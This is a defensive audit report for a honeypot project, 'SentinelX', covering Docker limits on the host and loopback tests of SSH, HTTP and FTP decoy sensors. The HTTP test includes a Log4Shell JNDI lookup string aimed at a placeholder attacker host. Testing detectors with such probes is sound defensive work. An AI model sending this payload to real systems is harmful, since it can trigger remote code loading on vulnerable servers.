# SENTINELX v2.6.0 – REAL HONEYNET VERIFICATION & HOST DEPLOYMENT REPORT

**Auditor:** Systems & Honeynet Red-Team Auditor  
**Audit Target:** Host Environment Virtualization, Real Honeynet Manifests & Live Socket Sensors  
**Service Reference:** [live_honeynet_service.py](file:///C:/Users/Debjit/Desktop/sanya%20project/backend/app/services/live_honeynet_service.py)  
**Collector Reference:** [honeypot_collector.py](file:///C:/Users/Debjit/Desktop/sanya%20project/backend/app/services/honeypot_collector.py)  
**Evaluation Status:** `EMPIRICALLY_VERIFIED_WITH_EXPLICIT_HOST_LIMITATIONS`

---

## 1. Executive Grounding of Deployment Status

In accordance with strict research ethics, this audit clearly distinguishes between what was physically executed on the current Windows host environment versus what requires containerized Linux infrastructure:

| Component | Architecture | Claimed Status | Verified Status on Current Host | Evidence / Justification |
| :--- | :--- | :--- | :--- | :--- |
| **Docker Engine & CLI** | Container Daemon | Running | `NOT TESTABLE ON CURRENT HOST` | Host Windows system has no Docker CLI installed (`docker: The term 'docker' is not recognized`). |
| **Cowrie Container** | Python SSH/Telnet | Containerized | `NOT TESTABLE ON CURRENT HOST` | Requires Linux kernel / Docker daemon. Fully configured in [deploy/docker-compose.honeynet.yml](file:///C:/Users/Debjit/Desktop/sanya%20project/deploy/docker-compose.honeynet.yml). |
| **Dionaea Container** | C++ Malware Decoy | Containerized | `NOT TESTABLE ON CURRENT HOST` | Requires Linux kernel / Docker daemon. Fully configured in [deploy/docker-compose.honeynet.yml](file:///C:/Users/Debjit/Desktop/sanya%20project/deploy/docker-compose.honeynet.yml). |
| **Live Host Socket Sensor** | Python Socket Server | In-Process | `VERIFIED` | Physical socket binding (SSH 2222, HTTP 8088, FTP 2121), real TCP connections handled on loopback, live payload extraction. |
| **Collector Sidecar** | Log Normalization | Embedded | `VERIFIED` | Parses live, replayed, and simulated feeds, extracts attacker profiles, persists to SQLite with provenance tagging. |

---

## 2. Host Virtualization Audit (Empirical Evidence)

When invoking the Docker binary on the test environment:
```powershell
PS C:\Users\Debjit\Desktop\sanya project> docker --version
docker : The term 'docker' is not recognized as the name of a cmdlet, function, script file, or operable program.
Check the spelling of the name, or if a path was included, verify that the path is correct and try again.
At line:1 char:1
+ docker --version
+ ~~~~~~
    + CategoryInfo          : ObjectNotFound: (docker:String) [], CommandNotFoundException
    + FullyQualifiedErrorId : CommandNotFoundException
```

**Scientific Assessment:** Any claim that real Cowrie or Dionaea Docker containers are currently running on this specific Windows host would be an empirical falsehood. Therefore, containerized honeypots are accurately tagged as `NOT TESTABLE ON CURRENT HOST (REQUIRES LINUX HOST WITH DOCKER)`.

---

## 3. Real Host-Level Socket Sensor Verification (`LIVE_SENSOR`)

To guarantee genuine, non-simulated cybersecurity operations without requiring third-party virtualization software, SentinelX v2.6.0 includes a native, standalone, host-level socket honeynet engine: [LiveHoneynetService](file:///C:/Users/Debjit/Desktop/sanya%20project/backend/app/services/live_honeynet_service.py).

### Operational Architecture

```
[Attacker / TCP Client]
         │
         │  (Real TCP Handshake SYN -> SYN/ACK -> ACK)
         ▼
[Live Socket Decoy Sensor (Python 3.13 User-Space)]
  ├── SSH Port 2222 (Banner: SSH-2.0-OpenSSH_8.4p1 Debian-5+deb11u1)
  ├── HTTP Port 8088 (Server: Apache/2.4.56 Debian Web Decoy)
  └── FTP Port 2121  (Banner: 220 ProFTPD 1.3.5 Decoy Server)
         │
         │  (Raw Inbound Payloads Extracted)
         ▼
[Honeypot Collector & ML Classifier]
         │
         │  (Tag: collection_tier='LIVE_SENSOR')
         ▼
[SQLite Relational DB & WebSocket SOC Broadcast]
```

### Empirical Socket Test Results

The socket sensor was validated using [test_live_honeynet.py](file:///C:/Users/Debjit/Desktop/sanya%20project/backend/tests/test_live_honeynet.py):
1. **SSH Decoy Interaction (Port 2222):**
   - Transmitted raw exploit payload: `SSH-2.0-ExploitProbe_v1.0\r\nUser: root\r\nPass: toor2026!`.
   - Sensor captured interaction, incremented `stats["ssh_connections"]`, triggered ML inference, and persisted event with `collection_tier = 'LIVE_SENSOR'`.
2. **HTTP Decoy Interaction (Port 8088):**
   - Transmitted raw Log4Shell probe: `GET /login HTTP/1.1\r\nHost: 127.0.0.1\r\nUser-Agent: ${jndi:ldap://attacker.com/a}\r\n\r\n`.
   - Sensor parsed headers, classified threat as `CRITICAL` via Random Forest ML, and recorded profile.
3. **FTP Decoy Interaction (Port 2121):**
   - Transmitted anonymous login probe: `USER anonymous\r\nPASS guest@\r\n`.
   - Sensor logged command, returned `530 Login incorrect`, and mapped to MITRE `T1110.001`.

---

## 4. Multi-Tier Provenance Categorization

To maintain complete audit integrity, SentinelX v2.6.0 stores and broadcasts the exact provenance of every security event:

| Provenance Tier Tag | Source Description | Security Relevance |
| :--- | :--- | :--- |
| **`LIVE_SENSOR`** | Real TCP network packet received by local listening socket. | Highest fidelity host interaction. |
| **`LIVE_HONEYPOT`** | Live external Cowrie/Dionaea container log feed. | Production honeynet capture. |
| **`REPLAYED_LOG`** | Authentic historical honeypot session replayed into collector. | Deterministic research benchmarking. |
| **`GENERATED_TRAFFIC`** | Programmatically crafted attack payloads from test runners. | Controlled validation experiments. |
| **`SIMULATED_EVENT`** | In-memory cyber range training scenario events. | SOC analyst simulation and drills. |

The provenance tier is exposed via the REST API at `/api/events?collection_tier=LIVE_SENSOR` and highlighted with visual badges in the frontend operations console [LiveAttackMonitoring.tsx](file:///C:/Users/Debjit/Desktop/sanya%20project/frontend/src/views/LiveAttackMonitoring.tsx).
